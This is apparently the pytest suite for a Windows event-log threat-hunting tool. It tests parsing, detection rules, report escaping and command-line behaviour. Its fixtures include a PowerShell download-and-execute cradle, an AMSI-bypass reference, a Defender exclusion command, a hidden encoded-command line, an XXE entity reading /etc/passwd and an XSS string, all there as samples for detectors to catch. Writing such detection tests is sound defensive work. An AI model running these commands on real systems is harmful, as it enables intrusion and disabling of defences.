import json
import subprocess
from pathlib import Path

import pytest

import evgen
from evgen import ev, fail, logon
from winhunt.cli import main
from winhunt.collect import build_query, collect
from winhunt.events import UnsafeXML, parse_file, parse_text
from winhunt.report import build_report, render_html
from winhunt.rules import RULES, run_rules

ROOT = Path(__file__).resolve().parent.parent


def ids(xml: str):
    return [f.rule.id for f in run_rules(parse_text(xml))]


# --- parsing -------------------------------------------------------------------------

def test_parses_wevtutil_output_without_root():
    events = parse_text(ev(4625, 0, {"TargetUserName": "bob", "IpAddress": "10.0.0.5"}) + "\r\n" + ev(4624, 1))
    assert [e.event_id for e in events] == [4625, 4624]
    assert events[0].get("TargetUserName") == "bob" and events[0].channel == "Security"
    assert events[0].time.year == 2026 and events[0].time.tzinfo is not None


def test_parses_event_viewer_saved_file_with_root_and_declaration():
    xml = '<?xml version="1.0" encoding="utf-8"?><Events>' + ev(1102, 0, {"SubjectUserName": "x"}) + "</Events>"
    assert parse_text(xml)[0].event_id == 1102


def test_utf16_file_from_powershell_redirect(tmp_path):
    p = tmp_path / "sec.xml"
    p.write_bytes(ev(4625, 0, {"TargetUserName": "çağrı"}).encode("utf-16"))
    assert parse_file(p)[0].get("TargetUserName") == "çağrı"


@pytest.mark.parametrize("payload", [
    '<!DOCTYPE x [<!ENTITY a "aaaa">]><Event/>',
    '<!ENTITY xxe SYSTEM "file:///etc/passwd">',
])
def test_dtd_and_entities_are_refused(payload):
    with pytest.raises(UnsafeXML):
        parse_text(payload)


def test_cli_rejects_dtd_file(tmp_path, capsys):
    p = tmp_path / "evil.xml"
    p.write_text('<!DOCTYPE lol [<!ENTITY a "a">]>', encoding="utf-8")
    assert main([str(p)]) == 2
    assert "not allowed" in capsys.readouterr().err


def test_malformed_xml_is_an_error_not_a_crash(tmp_path, capsys):
    p = tmp_path / "bad.xml"
    p.write_text("<Event><System>", encoding="utf-8")
    assert main([str(p)]) == 2


def test_events_without_system_or_id_are_skipped():
    assert parse_text("<Event xmlns='http://schemas.microsoft.com/win/2004/08/events/event'/>") == []


# --- rules: true positives and false-positive control ---------------------------------

def test_single_typo_is_not_brute_force():
    assert ids(fail(0, "cagri") + logon(5, "cagri")) == []


def test_brute_force_needs_burst_within_window():
    slow = "".join(fail(i * 60) for i in range(12))  # one per minute -> max 6 in 5 minutes
    assert "WH-001" not in ids(slow)
    fast = "".join(fail(i * 10) for i in range(12))
    assert "WH-001" in ids(fast)


def test_spraying_counts_distinct_users():
    xml = "".join(fail(i * 30, f"user{i}") for i in range(5))
    assert "WH-002" in ids(xml)
    assert "WH-002" not in ids("".join(fail(i * 30, f"user{i}") for i in range(4)))


def test_success_after_failures_is_critical_but_service_logons_ignored():
    fails = "".join(fail(i * 10) for i in range(6))
    findings = run_rules(parse_text(fails + logon(100)))
    hit = [f for f in findings if f.rule.id == "WH-003"]
    assert hit and hit[0].level == "critical" and hit[0].events[-1].event_id == 4624
    assert "WH-003" not in ids(fails + logon(100, logon_type="5"))
    assert "WH-003" not in ids(fails + logon(100, ip="10.9.9.9"))  # different source


def test_log_cleared_security_and_system():
    assert ids(ev(1102, 0, {"SubjectUserName": "x"})) == ["WH-004"]
    assert ids(ev(104, 0, provider="Microsoft-Windows-Eventlog")) == ["WH-004"]
    assert ids(ev(104, 0, provider="SomethingElse")) == []


def test_local_group_member_sid_is_resolved_and_none_group_ignored():
    # Exactly what a real Windows VM logged for New-LocalUser + Add-LocalGroupMember
    xml = (ev(4720, 0, {"TargetUserName": "winhunt_test", "TargetSid": "S-1-5-21-1-2-3-1001",
                        "SubjectUserName": "runneradmin"})
           + ev(4728, 0, {"TargetUserName": "None", "MemberName": "-", "MemberSid": "S-1-5-21-1-2-3-1001"})
           + ev(4732, 1, {"TargetUserName": "Administrators", "MemberName": "-",
                          "MemberSid": "S-1-5-21-1-2-3-1001", "SubjectUserName": "runneradmin"}))
    findings = run_rules(parse_text(xml))
    summaries = [f.summary for f in findings]
    assert len(findings) == 2 and not any("'None'" in s for s in summaries)
    assert "'winhunt_test' added to group 'Administrators' by 'runneradmin'" in summaries


def test_admin_group_add_is_high_other_group_medium():
    f = run_rules(parse_text(ev(4732, 0, {"TargetUserName": "Administrators", "MemberName": "x"})))
    assert f[0].level == "high"
    f = run_rules(parse_text(ev(4732, 0, {"TargetUserName": "Printers", "MemberName": "x"})))
    assert f[0].level == "medium"


@pytest.mark.parametrize("script,hit", [
    ("IEX (New-Object Net.WebClient).DownloadString('http://x/a')", True),
    ("[System.Text.Encoding]::UTF8.GetString([Convert]::FromBase64String($a)); iex $s", True),
    ("[Ref].Assembly.GetType('System.Management.Automation.AmsiUtils')", True),
    ("Add-MpPreference -ExclusionPath C:\\Temp", True),
    ("Add-Type -MemberDefinition '[DllImport(\"kernel32.dll\")] ...'; IEX $code", True),
    ("Get-ChildItem C:\\Users | Sort-Object Length", False),
    ("Invoke-WebRequest https://example.com/update.json", False),  # one weak signal alone is not enough
])
def test_powershell_script_blocks(script, hit):
    assert ("WH-006" in ids(ev(4104, 0, {"ScriptBlockText": script}))) is hit


def test_encoded_command_line():
    cmd = "powershell.exe -NoP -W Hidden -EncodedCommand SQBFAFgAIAAoAE4AZQB3AC0ATwBiAGoAZQBjAHQA"
    assert "WH-006" in ids(ev(4688, 0, {"NewProcessName": r"C:\x\powershell.exe", "CommandLine": cmd}))
    assert "WH-006" not in ids(ev(4688, 0, {"NewProcessName": r"C:\x\powershell.exe",
                                            "CommandLine": "powershell.exe -File backup.ps1"}))


def test_office_spawning_shell_both_sources():
    sec = ev(4688, 0, {"ParentProcessName": r"C:\Program Files\Microsoft Office\root\Office16\WINWORD.EXE",
                       "NewProcessName": r"C:\Windows\System32\cmd.exe", "CommandLine": "cmd /c ..."})
    sysmon = ev(1, 0, {"ParentImage": r"C:\x\EXCEL.EXE", "Image": r"C:\Windows\System32\mshta.exe"})
    assert ids(sec) == ["WH-007"] and ids(sysmon) == ["WH-007"]
    assert ids(ev(4688, 0, {"ParentProcessName": r"C:\x\explorer.exe",
                            "NewProcessName": r"C:\Windows\System32\cmd.exe"})) == []


def test_services_and_tasks():
    assert ids(ev(7045, 0, {"ServiceName": "x", "ImagePath": r"C:\Users\bob\AppData\Local\Temp\x.exe"})) == ["WH-008"]
    assert ids(ev(7045, 0, {"ServiceName": "Spooler", "ImagePath": r"C:\Windows\System32\spoolsv.exe"})) == []
    task = "<Task><Actions><Exec><Command>powershell.exe</Command><Arguments>-w hidden -c x</Arguments></Exec></Actions></Task>"
    f = run_rules(parse_text(ev(4698, 0, {"TaskName": "\\Updater", "TaskContent": task, "SubjectUserName": "x"})))
    assert f[0].rule.id == "WH-008" and "powershell.exe -w hidden" in f[0].details[0]


def test_rdp_from_public_ip_only():
    assert ids(logon(0, "a", "203.0.113.9", "10")) == []  # TEST-NET is documentation range, not global
    assert ids(logon(0, "a", "8.8.8.8", "10")) == ["WH-009"]
    assert ids(logon(0, "a", "192.168.1.5", "10")) == []


def test_defender_disabled_and_exclusion():
    assert ids(ev(5001, 0)) == ["WH-010"]
    f = run_rules(parse_text(ev(5007, 0, {"New Value": r"HKLM\SOFTWARE\Microsoft\Windows Defender\Exclusions\Paths\C:\x = 0x0"})))
    assert f[0].rule.id == "WH-010" and f[0].level == "medium"
    assert ids(ev(5007, 0, {"New Value": "Signature update"})) == []


def test_lsass_access_ignores_defender():
    assert ids(ev(10, 0, {"SourceImage": r"C:\x\mimi.exe", "TargetImage": r"C:\Windows\system32\lsass.exe",
                          "GrantedAccess": "0x1010"})) == ["WH-011"]
    assert ids(ev(10, 0, {"SourceImage": r"C:\ProgramData\Microsoft\Windows Defender\MsMpEng.exe",
                          "TargetImage": r"C:\Windows\system32\lsass.exe", "GrantedAccess": "0x1fffff"})) == []


def test_full_scenario_tells_the_story():
    findings = run_rules(parse_text(evgen.scenario()))
    got = {f.rule.id for f in findings}
    assert got == {f"WH-0{i:02d}" for i in (1, 2, 3, 4, 5, 6, 8, 10, 11)}
    assert findings[0].level == "critical"  # sorted worst first


def test_example_file_in_repo_matches_generator():
    assert (ROOT / "examples" / "attack-scenario.xml").exists()
    assert len(parse_file(ROOT / "examples" / "attack-scenario.xml")) == len(parse_text(evgen.scenario()))


def test_every_rule_documents_what_it_needs():
    for r, _ in RULES:
        assert r.needs and r.advice and r.mitre.startswith("T")


# --- report & CLI ------------------------------------------------------------------------

def test_html_escapes_attacker_controlled_fields():
    xml = ev(4104, 0, {"ScriptBlockText": "<script>alert(1)</script> IEX (New-Object Net.WebClient).DownloadString('x')"})
    events = parse_text(xml)
    html = render_html(build_report(events, run_rules(events), []))
    assert "<script>alert(1)" not in html and "&lt;script&gt;" in html and "default-src 'none'" in html


def test_cli_writes_reports_and_fail_on(tmp_path, capsys):
    out = tmp_path / "r"
    assert main([str(ROOT / "examples" / "attack-scenario.xml"), "--out", str(out)]) == 0
    data = json.loads((out / "report.json").read_text(encoding="utf-8"))
    assert data["summary"]["critical"] == 2 and data["events"]["total"] == 31
    assert main([str(ROOT / "examples" / "attack-scenario.xml"), "--fail-on", "critical"]) == 1
    assert "Findings: 2 critical" in capsys.readouterr().out


def test_cli_only_and_usage(tmp_path, capsys):
    assert main([str(ROOT / "examples" / "attack-scenario.xml"), "--only", "WH-004"]) == 0
    assert "WH-001" not in capsys.readouterr().out
    assert main([]) == 2
    assert main(["--live", "--days", "0"]) == 2


# --- live collection (Windows command is faked here) --------------------------------------

def test_query_contains_ids_and_time_window():
    q = build_query("Security", 2)
    assert "EventID=4625" in q and "timediff(@SystemTime) <= 172800000" in q


def test_collect_reports_denied_channels():
    calls = []

    def fake(cmd, capture_output, timeout):
        calls.append(cmd)
        if cmd[2] == "Security":
            return subprocess.CompletedProcess(cmd, 5, b"", b"Failed to read events. Access is denied.")
        if "Sysmon" in cmd[2]:
            return subprocess.CompletedProcess(cmd, 15007, b"", b"The specified channel could not be found.")
        return subprocess.CompletedProcess(cmd, 0, evgen.ev(7045, 0, {"ServiceName": "a",
                                                                      "ImagePath": r"C:\Users\Public\a.exe"}).encode(), b"")

    events, status = collect(1, runner=fake)
    assert "Administrator" in status["Security"] and "not present" in status["Microsoft-Windows-Sysmon/Operational"]
    assert status["System"].startswith("ok") and len(events) == 4
    assert all(c[1] == "qe" for c in calls)  # only ever queries, never clears or exports


def test_cli_live_with_fake_runner(capsys):
    def fake(cmd, capture_output, timeout):
        return subprocess.CompletedProcess(cmd, 0, b"", b"")
    assert main(["--live", "--days", "3"], runner=fake) == 0
    assert "[collect] Security: ok (0 events)" in capsys.readouterr().out
